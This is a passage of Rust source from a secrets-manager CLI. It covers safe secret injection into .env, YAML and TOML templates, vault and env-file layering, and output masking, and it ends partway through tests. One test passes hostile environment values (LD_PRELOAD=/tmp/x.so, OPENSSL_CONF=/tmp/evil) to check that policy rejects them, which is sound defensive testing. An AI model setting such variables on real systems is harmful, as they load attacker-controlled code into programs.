                    && line_prefix
                        .split_once('=')
                        .is_some_and(|(_, rhs)| rhs.trim().is_empty())
                    && (line_suffix.trim().is_empty() || line_suffix.trim_start().starts_with('#'));
                if standalone_rhs {
                    if env_needs_quoting(val) {
                        quote_env_value(val)
                    } else {
                        Ok(Zeroizing::new(val.to_owned()))
                    }
                } else if env_embedded_is_unsafe(val, line_prefix.chars().next_back()) {
                    bail!(
                        "cannot inject secret with line breaks, spaces or shell syntax characters into unquoted .env text; make the placeholder the whole value or quote it"
                    );
                } else {
                    Ok(Zeroizing::new(val.to_owned()))
                }
            }
            QuoteState::TomlMultilineDouble | QuoteState::TomlMultilineSingle => unreachable!(),
        },
        InjectFormat::Yaml => format_yaml_value(template, ph_start, line_prefix, line_suffix, val),
    }
}

fn format_yaml_value(
    template: &str,
    ph_start: usize,
    line_prefix: &str,
    line_suffix: &str,
    val: &str,
) -> Result<Zeroizing<String>> {
    match yaml_context_before(&template[..ph_start]) {
        YamlContext::Double => Ok(escape_basic_inner(val, true)),
        YamlContext::Single => {
            if has_line_break_or_control(val) {
                bail!(
                    "cannot inject multiline/control secret into single-quoted YAML string; use double quotes"
                );
            }
            Ok(Zeroizing::new(val.replace('\'', "''")))
        }
        YamlContext::Comment => {
            if has_line_break_or_control(val) {
                bail!("cannot inject multiline/control secret into a YAML comment");
            }
            Ok(Zeroizing::new(val.to_owned()))
        }
        YamlContext::BlockScalar {
            indentation,
            sets_indentation,
        } => format_yaml_block_scalar_value(val, indentation, sets_indentation),
        YamlContext::Plain {
            node_start,
            in_flow,
        } => {
            if node_start && yaml_suffix_ends_node(line_suffix, in_flow) {
                if yaml_needs_quoting(val) {
                    Ok(quote_double_escaped(val))
                } else {
                    Ok(Zeroizing::new(val.to_owned()))
                }
            } else if yaml_plain_text_is_unsafe(
                val,
                in_flow,
                node_start,
                // Indentation alone counts as the start of the line.
                line_prefix
                    .chars()
                    .next_back()
                    .filter(|_| !line_prefix.trim().is_empty()),
                line_suffix.chars().next(),
                yaml_suffix_ends_node(line_suffix, in_flow),
            ) {
                bail!(
                    "cannot inject secret with YAML syntax characters or line breaks into unquoted YAML text; make the placeholder the whole value or put it in double quotes"
                );
            } else {
                Ok(Zeroizing::new(val.to_owned()))
            }
        }
        YamlContext::Unknown => {
            if yaml_value_is_inert(val) {
                Ok(Zeroizing::new(val.to_owned()))
            } else {
                bail!(
                    "cannot tell where this YAML placeholder sits; put it in double quotes to inject this secret"
                );
            }
        }
    }
}

fn quote_double_escaped(val: &str) -> Zeroizing<String> {
    let mut quoted = Zeroizing::new(String::with_capacity(val.len() + 2));
    quoted.push('"');
    quoted.push_str(&escape_basic_inner(val, true));
    quoted.push('"');
    quoted
}

fn format_toml_value(template: &str, ph_start: usize, val: &str) -> Result<Zeroizing<String>> {
    match toml_quote_state_before(&template[..ph_start]) {
        QuoteState::Unquoted => Ok(quote_double_escaped(val)),
        QuoteState::Double => Ok(escape_basic_inner(val, true)),
        QuoteState::TomlMultilineDouble => Ok(escape_basic_inner(val, false)),
        QuoteState::Single => {
            if val.contains('\'')
                || val.contains('\n')
                || val.contains('\r')
                || val.chars().any(char::is_control)
            {
                bail!(
                    "cannot inject secret containing `'`, newline, or control char into single-quoted TOML string; use `\"...\"`"
                );
            }
            Ok(Zeroizing::new(val.to_owned()))
        }
        QuoteState::TomlMultilineSingle => {
            if val.contains("'''")
                || val
                    .chars()
                    .any(|c| c.is_control() && c != '\n' && c != '\t')
            {
                bail!(
                    "cannot inject secret containing `'''` or control char into TOML multiline literal string"
                );
            }
            Ok(Zeroizing::new(val.to_owned()))
        }
    }
}

/// Runs `dern run` with `--vault` overlays, `--env-file` files, `--env` overrides,
/// `dern://` resolution, `env_policy` enforcement, and default stdout/stderr secret masking.
pub async fn run_command(
    ctx: Ctx,
    vaults: &[String],
    env_files: &[PathBuf],
    env_overrides: &[String],
    clean: bool,
    no_masking: bool,
    command: &[String],
) -> Result<i32> {
    if vaults.is_empty() && env_files.is_empty() && env_overrides.is_empty() {
        bail!("pass at least one --vault, --env-file, or --env");
    }

    let parsed_env_files = env_files
        .iter()
        .map(|p| {
            let text = read_regular_file_bounded(p, "env file")?;
            parse_env_file_lines(&text)
        })
        .collect::<Result<Vec<_>>>()?;
    let parsed_env_overrides = parse_cli_env_overrides(env_overrides)?;

    let mut needs_secrets_backend = !vaults.is_empty();
    for (_, v) in parsed_env_files.iter().flatten() {
        if has_secret_ref_syntax(v)? {
            needs_secrets_backend = true;
        }
    }
    for (_, v) in &parsed_env_overrides {
        if has_secret_ref_syntax(v)? {
            needs_secrets_backend = true;
        }
    }

    let (mut final_env, mut secrets_to_mask) = if !needs_secrets_backend {
        let mut env = BTreeMap::new();
        for entries in parsed_env_files {
            for (k, v) in entries {
                validate_name(&k)?;
                env.insert(k, (*v).clone());
            }
        }
        for (k, v) in parsed_env_overrides {
            validate_name(&k)?;
            env.insert(k, (*v).clone());
        }
        validate_env(&env)?;
        (env, Vec::new())
    } else if let Some(mut client) = ctx.agent_session().await? {
        let mut source = AgentRunEnvSource::new(&mut client);
        resolve_run_env(
            &mut source,
            vaults,
            &parsed_env_files,
            &parsed_env_overrides,
            SystemClock.now(),
        )
        .await?
    } else {
        let (engine, contents) = ctx.engine().await?;
        let now_secs = SystemClock.now();
        let res = resolve_run_env_with_engine(
            &engine,
            vaults,
            &parsed_env_files,
            &parsed_env_overrides,
            now_secs,
        )
        .await;
        drop(contents);
        drop(engine);
        res?
    };

    drop(ctx);
    let mask = !no_masking;
    let res = spawn_env_masked(
        final_env.clone(),
        std::mem::take(&mut secrets_to_mask),
        clean,
        mask,
        command,
    )
    .await;
    zeroize_env_map(&mut final_env);
    res
}

/// Narrow backend source for resolving vault environment overlays and `dern://`
/// secret references during `dern run`.
#[async_trait::async_trait]
pub trait RunEnvSource {
    /// Evaluates and returns the validated `env` map for `vault`.
    async fn vault_env(&mut self, vault: &str) -> Result<BTreeMap<String, String>>;

    /// Resolves a parsed `dern://` [`SecretRef`] at Unix timestamp `now_secs`.
    async fn resolve_secret_ref(
        &mut self,
        secret_ref: &SecretRef,
        now_secs: u64,
    ) -> std::result::Result<Zeroizing<String>, ResolveError>;
}

/// [`RunEnvSource`] backed by an unlocked [`dern_agent::AgentClient`] session.
pub struct AgentRunEnvSource<'a> {
    client: &'a mut dern_agent::AgentClient,
}

impl<'a> AgentRunEnvSource<'a> {
    /// Creates a [`RunEnvSource`] talking to `client`.
    pub fn new(client: &'a mut dern_agent::AgentClient) -> Self {
        Self { client }
    }
}

#[async_trait::async_trait]
impl RunEnvSource for AgentRunEnvSource<'_> {
    async fn vault_env(&mut self, vault: &str) -> Result<BTreeMap<String, String>> {
        let mut res = self.client.env_for_vault(vault).await?;
        validate_env(&res.vars)?;
        Ok(std::mem::take(&mut res.vars))
    }

    async fn resolve_secret_ref(
        &mut self,
        secret_ref: &SecretRef,
        now_secs: u64,
    ) -> std::result::Result<Zeroizing<String>, ResolveError> {
        resolve_with_agent(self.client, secret_ref, now_secs).await
    }
}

/// [`RunEnvSource`] backed by a direct [`dern_core::engine::Engine`] instance.
pub struct EngineRunEnvSource<'a, N, T, C>
where
    N: dern_core::ports::Network,
    T: dern_core::ports::TrustStore,
    C: dern_core::ports::Clock,
{
    engine: &'a dern_core::engine::Engine<N, T, C>,
    resolver: EngineSecretResolver<'a, N, T, C>,
}

impl<'a, N, T, C> EngineRunEnvSource<'a, N, T, C>
where
    N: dern_core::ports::Network,
    T: dern_core::ports::TrustStore,
    C: dern_core::ports::Clock,
{
    /// Creates a [`RunEnvSource`] resolving directly against `engine`.
    pub fn new(engine: &'a dern_core::engine::Engine<N, T, C>) -> Self {
        Self {
            engine,
            resolver: EngineSecretResolver::new(engine),
        }
    }
}

#[async_trait::async_trait]
impl<N, T, C> RunEnvSource for EngineRunEnvSource<'_, N, T, C>
where
    N: dern_core::ports::Network,
    T: dern_core::ports::TrustStore,
    C: dern_core::ports::Clock,
{
    async fn vault_env(&mut self, vault: &str) -> Result<BTreeMap<String, String>> {
        let vref = resolve_vault(self.engine, vault).await?;
        let (evaluated, warnings) = self.engine.evaluate_with_warnings(&vref).await?;
        print_warnings(&warnings);
        match evaluated.env {
            Some(env) => {
                validate_env(&env)?;
                Ok(env)
            }
            None => Ok(self.engine.env(&vref).await?),
        }
    }

    async fn resolve_secret_ref(
        &mut self,
        secret_ref: &SecretRef,
        now_secs: u64,
    ) -> std::result::Result<Zeroizing<String>, ResolveError> {
        self.resolver.resolve_ref(secret_ref, now_secs).await
    }
}

/// Resolves multi-vault overlays, `--env-file` entries, and `--env` overrides
/// against any [`RunEnvSource`], returning `(final_env, mask_list)`.
pub async fn resolve_run_env<S: RunEnvSource>(
    source: &mut S,
    vaults: &[String],
    env_files: &[Vec<(String, Zeroizing<String>)>],
    env_overrides: &[(String, Zeroizing<String>)],
    now_secs: u64,
) -> Result<(BTreeMap<String, String>, Vec<Zeroizing<String>>)> {
    let mut final_env: BTreeMap<String, String> = BTreeMap::new();
    let mut secret_keys: BTreeMap<String, Zeroizing<String>> = BTreeMap::new();
    let mut resolved_refs: Vec<Zeroizing<String>> = Vec::new();

    let res: Result<()> = async {
        // 1. Multi-vault overlays in deterministic CLI order (later vaults override earlier ones).
        for vault_arg in vaults {
            let env = source.vault_env(vault_arg).await?;
            for (k, v) in env {
                if !v.is_empty() {
                    secret_keys.insert(k.clone(), Zeroizing::new(v.clone()));
                }
                final_env.insert(k, v);
            }
        }

        // 2. `--env-file` overlays in deterministic CLI order, resolving `dern://` refs.
        for entries in env_files {
            for (k, raw_v) in entries {
                validate_name(k)?;
                let mut had_ref = false;
                let resolved =
                    resolve_env_value(source, raw_v, &mut resolved_refs, &mut had_ref, now_secs)
                        .await?;
                if had_ref {
                    secret_keys.insert(k.clone(), resolved.clone());
                } else {
                    secret_keys.remove(k);
                }
                final_env.insert(k.clone(), (*resolved).clone());
            }
        }

        // 3. `--env KEY=VAL` overrides (highest precedence).
        for (k, raw_v) in env_overrides {
            validate_name(k)?;
            let mut had_ref = false;
            let resolved =
                resolve_env_value(source, raw_v, &mut resolved_refs, &mut had_ref, now_secs)
                    .await?;
            if had_ref {
                secret_keys.insert(k.clone(), resolved.clone());
            } else {
                secret_keys.remove(k);
            }
            final_env.insert(k.clone(), (*resolved).clone());
        }

        validate_env(&final_env)?;
        Ok(())
    }
    .await;

    if let Err(e) = res {
        zeroize_env_map(&mut final_env);
        return Err(e);
    }

    let mut mask_list: Vec<Zeroizing<String>> = secret_keys.into_values().collect();
    mask_list.extend(resolved_refs);
    Ok((final_env, mask_list))
}

/// Resolves multi-vault overlays, `--env-file` entries, and `--env` overrides against `engine`.
pub async fn resolve_run_env_with_engine<N, T, C>(
    engine: &dern_core::engine::Engine<N, T, C>,
    vaults: &[String],
    env_files: &[Vec<(String, Zeroizing<String>)>],
    env_overrides: &[(String, Zeroizing<String>)],
    now_secs: u64,
) -> Result<(BTreeMap<String, String>, Vec<Zeroizing<String>>)>
where
    N: dern_core::ports::Network,
    T: dern_core::ports::TrustStore,
    C: dern_core::ports::Clock,
{
    let mut source = EngineRunEnvSource::new(engine);
    resolve_run_env(&mut source, vaults, env_files, env_overrides, now_secs).await
}

fn has_secret_ref_syntax(raw: &str) -> Result<bool> {
    let trimmed = raw.trim();
    if trimmed
        .get(..7)
        .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
    {
        return Ok(true);
    }
    template_has_dern_placeholders(raw)
}

async fn resolve_env_value<S: RunEnvSource>(
    source: &mut S,
    raw: &str,
    resolved_refs: &mut Vec<Zeroizing<String>>,
    had_ref: &mut bool,
    now_secs: u64,
) -> Result<Zeroizing<String>> {
    let trimmed = raw.trim();
    if trimmed
        .get(..7)
        .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
    {
        *had_ref = true;
        let parsed = SecretRef::parse(trimmed)?;
        let val = source
            .resolve_secret_ref(&parsed, now_secs)
            .await
            .map_err(ResolveError::into_anyhow)?;
        if !val.is_empty() {
            resolved_refs.push(val.clone());
        }
        return Ok(val);
    }

    let mut out = Zeroizing::new(String::with_capacity(raw.len()));
    let mut idx = 0usize;
    while let Some(rel_open) = raw[idx..].find("{{") {
        let open = idx + rel_open;
        let after_open = open + 2;
        let Some(rel_close) = raw[after_open..].find("}}") else {
            if raw[after_open..]
                .trim_start()
                .get(..7)
                .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
            {
                bail!("unclosed `{{{{ dern://...` placeholder in environment value");
            }
            break;
        };
        let close = after_open + rel_close;
        let inner = raw[after_open..close].trim();
        if !inner
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
        {
            out.push_str(&raw[idx..close + 2]);
            idx = close + 2;
            continue;
        }
        *had_ref = true;
        let parsed = SecretRef::parse(inner)?;
        let val = source
            .resolve_secret_ref(&parsed, now_secs)
            .await
            .map_err(ResolveError::into_anyhow)?;
        if !val.is_empty() {
            resolved_refs.push(val.clone());
        }
        out.push_str(&raw[idx..open]);
        out.push_str(&val);
        idx = close + 2;
    }
    out.push_str(&raw[idx..]);
    Ok(out)
}

/// Parses `--env KEY=VALUE` arguments strictly.
pub fn parse_cli_env_overrides(raw: &[String]) -> Result<Vec<(String, Zeroizing<String>)>> {
    let mut out = Vec::with_capacity(raw.len());
    for entry in raw {
        let (k, v) = entry.split_once('=').with_context(|| {
            format!(
                "--env entry {:?} is not `KEY=VALUE`",
                sanitize_terminal(entry)
            )
        })?;
        validate_name(k)?;
        out.push((k.to_owned(), Zeroizing::new(v.to_owned())));
    }
    Ok(out)
}

/// Parses a `.env` file into ordered `(KEY, VALUE)` pairs.
pub fn parse_env_file_lines(input: &str) -> Result<Vec<(String, Zeroizing<String>)>> {
    let mut out = Vec::new();
    let chars: Vec<char> = input.chars().collect();
    let mut i = 0usize;
    let len = chars.len();

    while i < len {
        while i < len && matches!(chars[i], ' ' | '\t' | '\r' | '\n') {
            i += 1;
        }
        if i >= len {
            break;
        }
        if chars[i] == '#' {
            while i < len && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }

        let line_start = i;
        let mut eq_pos = None;
        while i < len && chars[i] != '\n' {
            if chars[i] == '=' && eq_pos.is_none() {
                eq_pos = Some(i);
            }
            i += 1;
        }
        let Some(eq) = eq_pos else {
            let line: String = chars[line_start..i].iter().collect();
            bail!(".env line missing `=`: {}", sanitize_terminal(line.trim()));
        };

        let raw_key: String = chars[line_start..eq].iter().collect();
        let key = raw_key
            .trim()
            .strip_prefix("export ")
            .unwrap_or(raw_key.trim())
            .trim()
            .to_owned();
        if key.is_empty() {
            bail!("empty key before `=` in .env file");
        }
        validate_name(&key)?;

        let mut v_idx = eq + 1;
        while v_idx < len && matches!(chars[v_idx], ' ' | '\t') {
            v_idx += 1;
        }

        let value = if v_idx < len && (chars[v_idx] == '"' || chars[v_idx] == '\'') {
            parse_quoted_env_value(&chars, &mut v_idx, &mut i, &key)?
        } else {
            let raw_val: String = chars[v_idx..i].iter().collect();
            let trimmed = raw_val.trim();
            let unquoted = if let Some((before, _)) = trimmed.split_once(" #") {
                before.trim_end()
            } else if let Some((before, _)) = trimmed.split_once("\t#") {
                before.trim_end()
            } else {
                trimmed
            };
            Zeroizing::new(unquoted.to_owned())
        };
        out.push((key, value));
    }
    Ok(out)
}

fn parse_quoted_env_value(
    chars: &[char],
    v_idx: &mut usize,
    i: &mut usize,
    key: &str,
) -> Result<Zeroizing<String>> {
    let len = chars.len();
    let quote = chars[*v_idx];
    *v_idx += 1;
    let mut val = Zeroizing::new(String::new());
    let mut closed = false;
    while *v_idx < len {
        let c = chars[*v_idx];
        *v_idx += 1;
        if c == quote {
            closed = true;
            break;
        }
        if quote == '"' && c == '\\' && *v_idx < len {
            let esc = chars[*v_idx];
            *v_idx += 1;
            match esc {
                'n' => val.push('\n'),
                'r' => val.push('\r'),
                't' => val.push('\t'),
                '\\' => val.push('\\'),
                '"' => val.push('"'),
                other => {
                    val.push('\\');
                    val.push(other);
                }
            }
        } else {
            val.push(c);
        }
    }
    if !closed {
        bail!(
            "unterminated quoted string for key {:?}",
            sanitize_terminal(key)
        );
    }
    while *v_idx < len && chars[*v_idx] != '\n' {
        if !matches!(chars[*v_idx], ' ' | '\t' | '\r') {
            if chars[*v_idx] == '#' {
                while *v_idx < len && chars[*v_idx] != '\n' {
                    *v_idx += 1;
                }
                break;
            }
            bail!(
                "unexpected trailing characters after quoted value for key {:?}",
                sanitize_terminal(key)
            );
        }
        *v_idx += 1;
    }
    *i = *v_idx;
    Ok(val)
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use dern_core::engine::{Engine, ItemInput, PERSONAL_SKEY};
    use dern_core::item::ItemType;
    use dern_core::nsid;
    use dern_core::ports::SpacePolicy;
    use dern_core::ports::SystemClock;
    use dern_core::ports::memory::{MemoryClient, MemoryNetwork, MemoryTrust};
    use dern_core::vault::VaultRef;

    use super::{
        InjectFormat, format_injected_value, parse_cli_env_overrides, parse_env_file_lines,
        render_template_with_engine, resolve_run_env_with_engine,
    };
    use crate::masking::run_masked_capture;
    use crate::secret_ref::EngineSecretResolver;

    #[tokio::test]
    async fn inject_preserves_env_yaml_json_toml_syntax_and_handles_allow_empty() {
        let net = MemoryNetwork::new();
        let (engine, _) = Engine::test_account(
            net.client("did:plc:alice", "alice.test"),
            MemoryTrust::default(),
            SystemClock,
            "cli",
        )
        .await
        .unwrap();
        let personal = VaultRef::parse(&format!(
            "at:space/did:plc:alice/{}/{}",
            nsid::VAULT_SPACE,
            PERSONAL_SKEY
        ))
        .unwrap();
        engine
            .put_item(
                &personal,
                ItemInput {
                    name: "App".into(),
                    kind: ItemType::parse("#Login").unwrap(),
                    fields: BTreeMap::from([
                        ("username".into(), "alice".into()),
                        ("password".into(), "p\"w\\#1: line2\nend".into()),
                    ]),
                    notes: None,
                },
            )
            .await
            .unwrap();

        let mut resolver = EngineSecretResolver::new(&engine);
        let now = 1_700_000_000u64;

        // JSON escaping preserves valid JSON both quoted and unquoted.
        let json_tpl = r#"{"user":"{{ dern://Personal/App/username }}","pass":"{{ dern://Personal/App/password }}","raw":{{ dern://Personal/App/password }}}"#;
        let json_out =
            render_template_with_engine(&mut resolver, json_tpl, InjectFormat::Json, false, now)
                .await
                .unwrap();
        let parsed_json: serde_json::Value = serde_json::from_str(&json_out).unwrap();
        assert_eq!(parsed_json["user"], "alice");
        assert_eq!(parsed_json["pass"], "p\"w\\#1: line2\nend");
        assert_eq!(parsed_json["raw"], "p\"w\\#1: line2\nend");

        // .env preserves quoting for special chars and leaves simple values unquoted; re-parses identically!
        let env_tpl = "USER={{ dern://Personal/App/username }}\nPASS={{ dern://Personal/App/password }}\nKEEP={{ .Helm.Val }}\n";
        let env_out =
            render_template_with_engine(&mut resolver, env_tpl, InjectFormat::Env, false, now)
                .await
                .unwrap();
        assert!(env_out.contains("USER=alice\n"));
        assert!(env_out.contains("KEEP={{ .Helm.Val }}\n"));
        let reparsed =
            parse_env_file_lines(&env_out.replace("KEEP={{ .Helm.Val }}\n", "")).unwrap();
        assert_eq!(reparsed[0].1.as_str(), "alice");
        assert_eq!(reparsed[1].1.as_str(), "p\"w\\#1: line2\nend");

        // YAML quotes tricky scalars while keeping clean scalars plain.
        let yaml_tpl =
            "user: {{ dern://Personal/App/username }}\npass: {{ dern://Personal/App/password }}\n";
        let yaml_out =
            render_template_with_engine(&mut resolver, yaml_tpl, InjectFormat::Yaml, false, now)
                .await
                .unwrap();
        assert!(yaml_out.contains("user: alice\n"));
        assert!(yaml_out.contains("pass: \"p\\\"w\\\\#1: line2\\nend\"\n"));

        // TOML escapes basic strings and auto-quotes unquoted RHS.
        let toml_tpl = "user = \"{{ dern://Personal/App/username }}\"\npass = {{ dern://Personal/App/password }}\n";
        let toml_out =
            render_template_with_engine(&mut resolver, toml_tpl, InjectFormat::Toml, false, now)
                .await
                .unwrap();
        assert!(toml_out.contains("user = \"alice\"\n"));
        assert!(toml_out.contains("pass = \"p\\\"w\\\\#1: line2\\nend\"\n"));

        // Unresolved ref fails without `--allow-empty`, succeeds with empty when set.
        let missing_tpl = "MISSING=\"{{ dern://Personal/App/nonexistent }}\"";
        assert!(
            render_template_with_engine(&mut resolver, missing_tpl, InjectFormat::Env, false, now)
                .await
                .is_err()
        );
        let allowed_out =
            render_template_with_engine(&mut resolver, missing_tpl, InjectFormat::Env, true, now)
                .await
                .unwrap();
        assert_eq!(allowed_out.as_str(), "MISSING=\"\"");
    }

    async fn seed_multi_vault_engine() -> Engine<MemoryClient, MemoryTrust, SystemClock> {
        let net = MemoryNetwork::new();
        let (engine, _) = Engine::test_account(
            net.client("did:plc:alice", "alice.test"),
            MemoryTrust::default(),
            SystemClock,
            "cli",
        )
        .await
        .unwrap();
        let base_v = engine
            .create_vault("Base", SpacePolicy::Personal, None)
            .await
            .unwrap();
        let prod_v = engine
            .create_vault("Prod", SpacePolicy::Personal, None)
            .await
            .unwrap();

        engine
            .put_item(
                &base_v,
                ItemInput {
                    name: "env".into(),
                    kind: ItemType::parse("#Env").unwrap(),
                    fields: BTreeMap::from([
                        ("SHARED".into(), "from-base".into()),
                        ("BASE_ONLY".into(), "base-secret-111".into()),
                    ]),
                    notes: None,
                },
            )
            .await
            .unwrap();
        engine
            .put_item(
                &prod_v,
                ItemInput {
                    name: "env".into(),
                    kind: ItemType::parse("#Env").unwrap(),
                    fields: BTreeMap::from([
                        ("SHARED".into(), "from-prod-222".into()),
                        ("FILE_REF".into(), "before-file".into()),
                    ]),
                    notes: None,
                },
            )
            .await
            .unwrap();
        engine
            .put_item(
                &prod_v,
                ItemInput {
                    name: "Stripe".into(),
                    kind: ItemType::parse("#ApiKey").unwrap(),
                    fields: BTreeMap::from([("key".into(), "sk_live_999888".into())]),
                    notes: None,
                },
            )
            .await
            .unwrap();
        engine
    }

    #[tokio::test]
    async fn multi_vault_overlays_env_file_precedence_env_policy_and_masking() {
        let engine = seed_multi_vault_engine().await;

        let env_file_entries = parse_env_file_lines(
            "FILE_REF=dern://Prod/Stripe/key\nOVERRIDE_ME=from-file\nPLAIN_PORT=8080\n",
        )
        .unwrap();
        let cli_overrides = parse_cli_env_overrides(&[
            "OVERRIDE_ME=postgres://{{ dern://Prod/Stripe/key }}@db/app".to_owned(),
        ])
        .unwrap();

        let (final_env, secrets) = resolve_run_env_with_engine(
            &engine,
            &["Base".to_owned(), "Prod".to_owned()],
            &[env_file_entries],
            &cli_overrides,
            1_700_000_000,
        )
        .await
        .unwrap();

        assert_eq!(final_env["BASE_ONLY"], "base-secret-111");
        assert_eq!(final_env["SHARED"], "from-prod-222");
        assert_eq!(final_env["FILE_REF"], "sk_live_999888");
        assert_eq!(final_env["PLAIN_PORT"], "8080");
        assert_eq!(final_env["OVERRIDE_ME"], "postgres://sk_live_999888@db/app");

        let (code, stdout, _) = run_masked_capture(
            final_env,
            secrets,
            false,
            true,
            &[
                "sh".into(),
                "-c".into(),
                "printf '%s|%s|%s|%s\n' \"$BASE_ONLY\" \"$SHARED\" \"$FILE_REF\" \"$PLAIN_PORT\""
                    .into(),
            ],
        )
        .await
        .unwrap();
        assert_eq!(code, 0);
        assert_eq!(
            String::from_utf8(stdout).unwrap(),
            "<concealed by dern>|<concealed by dern>|<concealed by dern>|8080\n"
        );

        // Forbidden env_policy variable in `--env` or `--env-file` fails closed.
        assert!(parse_cli_env_overrides(&["LD_PRELOAD=/tmp/x.so".into()]).is_err());
        assert!(parse_env_file_lines("OPENSSL_CONF=/tmp/evil\n").is_err());
    }

    #[tokio::test]
    async fn run_env_syntax_ignores_helm_and_rejects_unclosed_dern_placeholders() {
        let net = MemoryNetwork::new();
        let (engine, _) = Engine::test_account(
            net.client("did:plc:alice", "alice.test"),
            MemoryTrust::default(),
            SystemClock,
            "cli",
        )
        .await
        .unwrap();

        assert!(!super::has_secret_ref_syntax("hello {{ .Helm.Val }}").unwrap());
        assert!(super::has_secret_ref_syntax("dern://Prod/Stripe/key").unwrap());
        assert!(super::has_secret_ref_syntax("prefix-{{ dern://Prod/Stripe/key }}").unwrap());
        assert!(super::has_secret_ref_syntax("prefix-{{ dern://Prod/Stripe/key").is_err());
        assert!(
            resolve_run_env_with_engine(
                &engine,
                &[],
                &[],
                &[(
                    "BAD".into(),
                    zeroize::Zeroizing::new("x-{{ dern://Prod/Stripe/key".into())
                )],
                1_700_000_000,
            )
            .await
            .is_err()
        );
    }

    #[tokio::test]
    async fn inject_non_dern_template_requires_no_keyring_and_writes_private_0600() {
        let dir = tempfile::tempdir().unwrap();
        let ctx = crate::context::Ctx::new(Some(dir.path().join("no-keyring-home")));
        let in_tpl = dir.path().join("app.yaml.tpl");
        let out_file = dir.path().join("rendered.yaml");
        std::fs::write(&in_tpl, "helm: \"{{ .Values.tag }}\"\n").unwrap();

        let code = super::inject(
            &ctx,
            Some(&in_tpl),
            Some(&out_file),
            InjectFormat::Auto,
            false,
        )
        .await
        .unwrap();
        assert_eq!(code, 0);
        assert_eq!(
            std::fs::read_to_string(&out_file).unwrap(),
            "helm: \"{{ .Values.tag }}\"\n"
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = std::fs::metadata(&out_file).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    #[tokio::test]
    #[allow(clippy::too_many_lines)] // includes inline DummyAgentBackend fixture for full IPC parity test
    async fn shared_resolve_run_env_matches_between_agent_and_engine_sources() {
        use std::sync::Arc;
        use std::time::Duration;

        use dern_agent::{
            AgentBackend, AgentBackendFactory, AgentClient, AgentConfig, AgentServer,
            ConcealedClipboard, DefaultApprovalHandler, LockTrigger, ManualClockSource,
            MockClipboardBackend, NoopLockWatcher, UnlockMethod,
        };

        struct DummyAgentFactory;

        #[async_trait::async_trait]
        impl AgentBackendFactory for DummyAgentFactory {
            async fn unlock(
                &self,
                _method: &UnlockMethod,
                _profile_did: Option<&str>,
            ) -> dern_agent::Result<Box<dyn AgentBackend>> {
                Ok(Box::new(DummyAgentBackend))
            }
        }

        struct DummyAgentBackend;

        #[async_trait::async_trait]
        impl AgentBackend for DummyAgentBackend {
            fn active_did(&self) -> Option<String> {
                Some("did:plc:alice".into())
            }
            fn active_label(&self) -> Option<String> {
                Some("Personal".into())
            }
            fn profile_count(&self) -> usize {
                1
            }
            async fn list_profiles(
                &self,
            ) -> dern_agent::Result<(Vec<dern_agent::ProfileInfo>, Option<String>)> {
                Ok((Vec::new(), Some("did:plc:alice".into())))
            }
            async fn switch_profile(&mut self, _did: &str) -> dern_agent::Result<()> {
                Ok(())
            }
            async fn list_vaults(&self) -> dern_agent::Result<Vec<dern_agent::VaultSummary>> {
                Ok(vec![
                    dern_agent::VaultSummary {
                        vault: "Base".into(),
                        name: "Base".into(),
                        epoch: 0,
                        role: Some("owner".into()),
                        item_count: 0,
                    },
                    dern_agent::VaultSummary {
                        vault: "Prod".into(),
                        name: "Prod".into(),
                        epoch: 0,
                        role: Some("owner".into()),
                        item_count: 1,
                    },
                ])
            }
            async fn resolve_vault(
                &self,
                vault: &str,
            ) -> dern_agent::Result<dern_agent::VaultSummary> {
                self.list_vaults()
                    .await?
                    .into_iter()
                    .find(|v| v.name == vault)
                    .ok_or_else(|| dern_agent::AgentError::NotFound(format!("vault {vault:?}")))
            }
            async fn search_items(
                &self,
                vault: Option<&str>,
                _query: &str,
                _include_archived: bool,
                _include_trashed: bool,
            ) -> dern_agent::Result<Vec<dern_agent::ItemSearchResult>> {
                if vault.is_some_and(|v| v != "Prod") {
                    return Ok(Vec::new());
                }
                Ok(vec![dern_agent::ItemSearchResult {
                    vault: "Prod".into(),
                    item_id: "stripe-1".into(),
                    name: "Stripe".into(),
                    kind: "#ApiKey".into(),
                    tags: Vec::new(),
                    urls: Vec::new(),
                    favorite: false,
                    archived: false,
                    trashed: false,
                    has_totp: false,
                    updated_at: 0,
                }])
            }
            async fn get_item(
                &self,
                _vault: &str,
                _name_or_id: &str,
            ) -> dern_agent::Result<dern_agent::ItemDetail> {
                Ok(dern_agent::ItemDetail {
                    vault: "Prod".into(),
                    item_id: "stripe-1".into(),
                    name: "Stripe".into(),
                    kind: "#ApiKey".into(),
                    version: 1,
                    fields: BTreeMap::from([("key".into(), "sk_live_999888".into())]),
                    evaluated: serde_json::Value::Null,
                    notes: None,
                    tags: Vec::new(),
                    favorite: false,
                    archived: false,
                    needs_rotation: false,
                    urls: Vec::new(),
                    sections: Vec::new(),
                })
            }
            async fn put_item(
                &self,
                _vault: &str,
                _item: dern_agent::PutItemPayload,
            ) -> dern_agent::Result<(String, String, u64)> {
                Err(dern_agent::AgentError::Unsupported("none".into()))
            }
            async fn get_totp(
                &self,
                _vault: &str,
                _name_or_id: &str,
            ) -> dern_agent::Result<dern_agent::TotpResult> {
                Err(dern_agent::AgentError::NotFound("none".into()))
            }
            async fn env_for_vault(
                &self,
                vault: &str,
            ) -> dern_agent::Result<dern_agent::EnvResult> {
                let vars = match vault {
                    "Base" => BTreeMap::from([
                        ("BASE_ONLY".into(), "base-secret-111".into()),
                        ("SHARED".into(), "from-base".into()),
                        ("OVERRIDE_ME".into(), "from-vault".into()),
                    ]),
                    "Prod" => BTreeMap::from([("SHARED".into(), "from-prod-222".into())]),
                    _ => return Err(dern_agent::AgentError::NotFound(vault.to_owned())),
                };
                Ok(dern_agent::EnvResult {
                    vault: vault.to_owned(),
                    vars,
                })
            }
            async fn create_passkey(
                &self,
                _vault: &str,
                _req: dern_agent::PasskeyCreatePayload,
            ) -> dern_agent::Result<dern_agent::PasskeyCreatedResult> {
                Err(dern_agent::AgentError::Unsupported("none".into()))
            }
            async fn get_passkey_assertion(
                &self,
                _vault: Option<&str>,
                _req: dern_agent::PasskeyAssertionPayload,
